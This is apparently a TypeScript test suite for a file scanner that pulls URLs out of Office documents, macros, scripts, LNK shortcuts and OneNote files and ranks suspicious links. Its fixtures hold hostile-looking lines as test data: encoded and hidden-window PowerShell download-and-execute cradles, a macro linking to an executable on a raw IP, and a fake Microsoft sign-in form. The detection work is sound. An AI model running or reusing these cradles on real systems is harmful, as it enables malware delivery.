import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { collectUrls, decodeBase64Tokens, decodeCharCodes, urlsFromText } from '../shared/fileContent/urls';
import { LIMITS } from '../shared/fileContent/limits';
import type { UrlHit } from '../shared/fileContent/types';
import { cfb, docx, doc, enc, hasTitle, run, vbaProject, zip } from './contentFixtures';

const hits = (text: string, kind: UrlHit['kind'] = 'text', textKind: Parameters<typeof urlsFromText>[5] = 'text'): UrlHit[] => { const out: UrlHit[] = []; urlsFromText(text, kind, 'e', (h) => out.push(h), textKind); return out; };
const urls = (text: string, textKind: Parameters<typeof urlsFromText>[5] = 'text') => hits(text, 'text', textKind).map((h) => `${h.raw}${h.decoded ? `|${h.decoded}` : ''}`);

describe('URL extraction forms', () => {
  it('plain URLs, trimming trailing punctuation', () => {
    assert.deepEqual(urls('See https://a.example/x, and (http://b.example/y).'), ['https://a.example/x', 'http://b.example/y']);
  });
  it('defanged forms', () => {
    const r = urls('Visit hxxp://def[.]example/path and hxxps://other(dot)example/z now');
    assert.ok(r.includes('http://def.example/path|defanged'), JSON.stringify(r));
    assert.ok(r.some((x) => x.startsWith('https://other.example/z') && x.endsWith('|defanged')), JSON.stringify(r));
  });
  it('URL-encoded forms, even double-encoded', () => {
    assert.ok(urls('go https%3A%2F%2Fenc.example%2Fa%3Fb%3D1 now').includes('https://enc.example/a?b=1|url-encoded'));
    assert.ok(urls('x=https%253A%252F%252Fdouble.example%252Fp').some((x) => x.startsWith('https://double.example/p') && x.endsWith('|url-encoded')));
  });
  it('base64 inside code, and a second layer (depth 2)', () => {
    const one = Buffer.from('http://b64.example/p').toString('base64');
    assert.ok(urls(`s = "${one}"`, 'macro').includes('http://b64.example/p|base64'));
    const two = Buffer.from(`run ${one} end`).toString('base64');
    assert.ok(urls(`s = "${two}"`, 'script').some((x) => x.startsWith('http://b64.example/p')), 'nested layer found');
    assert.equal(urls(`s = "${one}"`, 'text').filter((x) => x.includes('b64.example')).length, 0, 'prose is not decoded');
  });
  it('base64 UTF-16LE (PowerShell -enc) and character codes', () => {
    const ps = Buffer.from('IEX (New-Object Net.WebClient).DownloadString("http://enc.example/a.ps1")', 'utf16le').toString('base64');
    assert.ok(urls(`powershell -enc ${ps}`, 'script').some((x) => x.startsWith('http://enc.example/a.ps1')));
    const chr = 'x = ' + Array.from('http://chr.example/a', (c) => `Chr(${c.charCodeAt(0)})`).join(' & ');
    assert.ok(urls(chr, 'macro').some((x) => x.startsWith('http://chr.example/a') && x.endsWith('|char-codes')));
    assert.deepEqual(decodeCharCodes(`String.fromCharCode(${[...'http://x.test'].map((c) => c.charCodeAt(0)).join(',')})`), ['http://x.test']);
    assert.deepEqual(decodeBase64Tokens('QUJD'), [], 'short tokens are ignored');
  });
  it('does not blow up on a huge token or hostile base64', () => {
    assert.doesNotThrow(() => urls('A'.repeat(500_000), 'macro'));
    assert.doesNotThrow(() => urls('====' + 'A'.repeat(100) + '!', 'script'));
  });
});

describe('URL sources, de-duplication, ranking and caps', () => {
  it('finds URLs from every source kind with the entry and kind recorded', async () => {
    const bin = cfb(vbaProject([{ name: 'M', code: 'Sub A()\r\n u = "http://macro.example/m"\r\nEnd Sub' }]));
    const r = await run(docx({
      paragraphs: ['Body link http://text.example/t'], rels: [{ type: 'hyperlink', target: 'https://link.example/h', external: true }, { type: 'attachedTemplate', target: 'https://tpl.example/t.dotm', external: true }, { type: 'oleObject', target: 'https://rel.example/o', external: true }],
      extra: [{ name: 'word/vbaProject.bin', data: bin }],
    }), 'a.docx');
    const kind = (host: string) => r.urls.find((u) => u.host === host)?.sources.map((s) => s.kind);
    assert.deepEqual(kind('text.example'), ['text']);
    assert.deepEqual(kind('link.example'), ['hyperlink']);
    assert.deepEqual(kind('tpl.example'), ['template']);
    assert.deepEqual(kind('rel.example'), ['relationship']);
    assert.deepEqual(kind('macro.example'), ['macro']);
    const html = await run('<form action="https://form.example/p"><input></form><a href="https://a.example/x">x</a><img src="https://img.example/i.png"><script>var u="http://script.example/s"</script>', 'p.html');
    assert.deepEqual(html.urls.find((u) => u.host === 'form.example')?.sources.map((s) => s.kind), ['form-action']);
    assert.deepEqual(html.urls.find((u) => u.host === 'a.example')?.sources.map((s) => s.kind), ['hyperlink']);
    assert.deepEqual(html.urls.find((u) => u.host === 'img.example')?.sources.map((s) => s.kind), ['attribute']);
    assert.ok(html.urls.find((u) => u.host === 'script.example')?.sources.some((s) => s.kind === 'script'));
    assert.ok(r.urls.every((u) => u.sources.every((s) => s.entry.length > 0)));
  });
  it('de-duplicates across places and keeps every source and the occurrence count', () => {
    const c = collectUrls([
      { raw: 'https://dup.example/a#frag', kind: 'text', entry: 'one' }, { raw: 'https://dup.example/a', kind: 'hyperlink', entry: 'two' },
      { raw: 'HTTPS://DUP.example/a', kind: 'text', entry: 'one' },
    ]);
    assert.equal(c.records.length, 1);
    assert.equal(c.total, 1);
    assert.equal(c.records[0].hits, 3);
    assert.deepEqual(c.records[0].sources.map((s) => s.kind).sort(), ['hyperlink', 'text']);
  });
  it('ranks template and macro URLs first, then form actions, then hyperlinks and text; traits raise rank', () => {
    const c = collectUrls([
      { raw: 'https://plain.example/t', kind: 'text', entry: 'e' }, { raw: 'https://link.example/h', kind: 'hyperlink', entry: 'e' },
      { raw: 'https://form.example/f', kind: 'form-action', entry: 'e' }, { raw: 'https://macro.example/m', kind: 'macro', entry: 'e' },
      { raw: 'https://tpl.example/t', kind: 'template', entry: 'e' },
    ]);
    assert.deepEqual(c.records.map((r) => r.host), ['tpl.example', 'macro.example', 'form.example', 'link.example', 'plain.example']);
    const boosted = collectUrls([{ raw: 'https://plain.example/t', kind: 'text', entry: 'e' }, { raw: 'https://bit.ly/abc', kind: 'text', entry: 'e' }, { raw: 'http://203.0.113.9/x.exe', kind: 'text', entry: 'e' }, { raw: 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=11111111-2222-3333-4444-555555555555&response_type=code', kind: 'text', entry: 'e' }]);
    assert.equal(boosted.records[boosted.records.length - 1].host, 'plain.example', 'a plain text URL ranks last');
    assert.ok(boosted.records.find((r) => r.host === 'bit.ly')!.reasons.includes('link shortener'));
    assert.ok(boosted.records.find((r) => r.host === '203.0.113.9')!.reasons.includes('IP address host'));
    assert.ok(boosted.records.find((r) => r.host === '203.0.113.9')!.reasons.includes('executable or archive file'));
    assert.ok(boosted.records.find((r) => r.host === 'login.microsoftonline.com')!.reasons.includes('Microsoft sign-in / OAuth'));
    const multi = collectUrls([{ raw: 'https://m.example/a', kind: 'text', entry: 'one' }, { raw: 'https://m.example/a', kind: 'text', entry: 'two' }]);
    assert.ok(multi.records[0].reasons.some((x) => /appears in 2 places/.test(x)));
  });
  it('caps the kept URLs and reports the true total and what was cut', async () => {
    const text = Array.from({ length: LIMITS.maxUrls + 120 }, (_, i) => `https://h${i}.example/p`).join('\n');
    const r = await run(text, 'many.txt');
    assert.equal(r.urls.length, LIMITS.maxUrls);
    assert.equal(r.urlTotal, LIMITS.maxUrls + 120);
    assert.equal(r.urlsCut, 120);
  });
  it('counts candidates that could not be parsed instead of dropping them silently', () => {
    const c = collectUrls([{ raw: 'http://', kind: 'text', entry: 'e' }, { raw: 'https://ok.example/', kind: 'text', entry: 'e' }]);
    assert.equal(c.records.length, 1);
    assert.equal(c.rejected, 1);
  });
  it('does not list namespace identifiers, but keeps a real hyperlink to the same host', () => {
    const c = collectUrls([{ raw: 'http://schemas.openxmlformats.org/x', kind: 'text', entry: 'e' }, { raw: 'https://www.w3.org/', kind: 'hyperlink', entry: 'e' }]);
    assert.deepEqual(c.records.map((r) => r.url.includes('w3.org')), [true]);
  });
});

describe('stretch formats and remaining rules', () => {
  it('reads LNK strings (target and arguments) and flags the shortcut', async () => {
    const args = Array.from('-nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString(\'http://lnk.example/a\')"', (c) => [c.charCodeAt(0), 0]).flat();
    const lnk = Uint8Array.from([0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46, ...new Array(60).fill(0), ...enc('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'), 0, ...args]);
    const r = await run(zip([{ name: 'invoice.lnk', data: lnk }]), 'a.zip');
    assert.ok(hasTitle(r, /shortcut/));
    assert.ok(r.urls.some((u) => u.url.startsWith('http://lnk.example/a')));
    assert.ok(hasTitle(r, /downloads and runs code|downloads from the internet|PowerShell/));
  });
  it('opens OneNote embedded files and flags them', async () => {
    const guid = [0xe7, 0x16, 0xe3, 0xbd, 0x65, 0x26, 0x11, 0x45, 0xa4, 0xc4, 0x8d, 0x4d, 0x0b, 0x7a, 0x9e, 0xac];
    const payload = enc('MZ' + 'x'.repeat(100) + 'http://one.example/p');
    const onenote = Uint8Array.from([0xe4, 0x52, 0x5c, 0x7b, 0x8c, 0xd8, 0xa7, 0x4d, 0xae, 0xb1, 0x53, 0x78, 0xd0, 0x29, 0x96, 0xd3, ...new Array(64).fill(0), ...guid, payload.length, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, ...payload]);
    const r = await run(onenote, 'n.one');
    assert.equal(r.kind, 'onenote');
    assert.ok(hasTitle(r, /OneNote section embeds files/));
    assert.ok(r.entries.some((e) => /onenote-embedded-1/.test(e.path) && e.flags.includes('executable')));
  });
  it('ActiveX controls and sign-in look-alikes: positive and benign', async () => {
    const ax = await run(docx({ extra: [{ name: 'word/activeX/activeX1.xml', data: '<ocx/>' }, { name: 'word/activeX/activeX1.bin', data: 'x' }] }), 'a.docx');
    assert.ok(hasTitle(ax, /ActiveX/));
    const login = await run('<html><body><h1>Sign in to Microsoft</h1><form><input type="email" name="user"><input type="password" name="pw"></form></body></html>', 'l.html');
    assert.ok(hasTitle(login, /Brand-styled login page/));
    const ok = await run('<html><body><h1>Newsletter about Microsoft Office tips</h1><p>Sign in to read more on our site.</p></body></html>', 'n.html');
    assert.ok(!hasTitle(ok, /Brand-styled login/));
  });
  it('payment-style names: a macro doc fires, an ordinary invoice and a non-invoice macro doc do not', async () => {
    const bin = cfb(vbaProject([{ name: 'M', code: 'Sub A()\r\nEnd Sub' }]));
    const macroDoc = (name: string) => run(docx({ extra: [{ name: 'word/vbaProject.bin', data: bin }] }), name);
    assert.ok(hasTitle(await macroDoc('Invoice_2291.docm'), /named like an invoice/));
    assert.ok(!hasTitle(await macroDoc('Team-handbook.docm'), /named like an invoice/));
    assert.ok(!hasTitle(await run(docx({}), 'Invoice_2291.docx'), /named like an invoice/));
    assert.ok(!hasTitle(await run(doc('x'), 'Invoice_77.doc'), /named like an invoice/));
  });
  it('url-traits: concealed, executable, IP and shortener links fire; ordinary links do not', async () => {
    const bad = await run(doc('x', [{ name: 'M', code: `Sub A()\r\n u = "${Buffer.from('http://hid.example/p').toString('base64')}"\r\n d = "http://203.0.113.5/payload.exe"\r\nEnd Sub` }]), 'u.doc');
    assert.ok(hasTitle(bad, /Links hidden by encoding/));
    assert.ok(hasTitle(bad, /executable or archive file/));
    assert.ok(hasTitle(bad, /raw IP address/));
    assert.ok(hasTitle(bad, /Macro or script contains web addresses/));
    const ok = await run('Docs at https://example.org/guide and https://www.wikipedia.org/', 'o.txt');
    assert.equal(ok.findings.filter((f) => f.severity !== 'info').length, 0);
  });
});
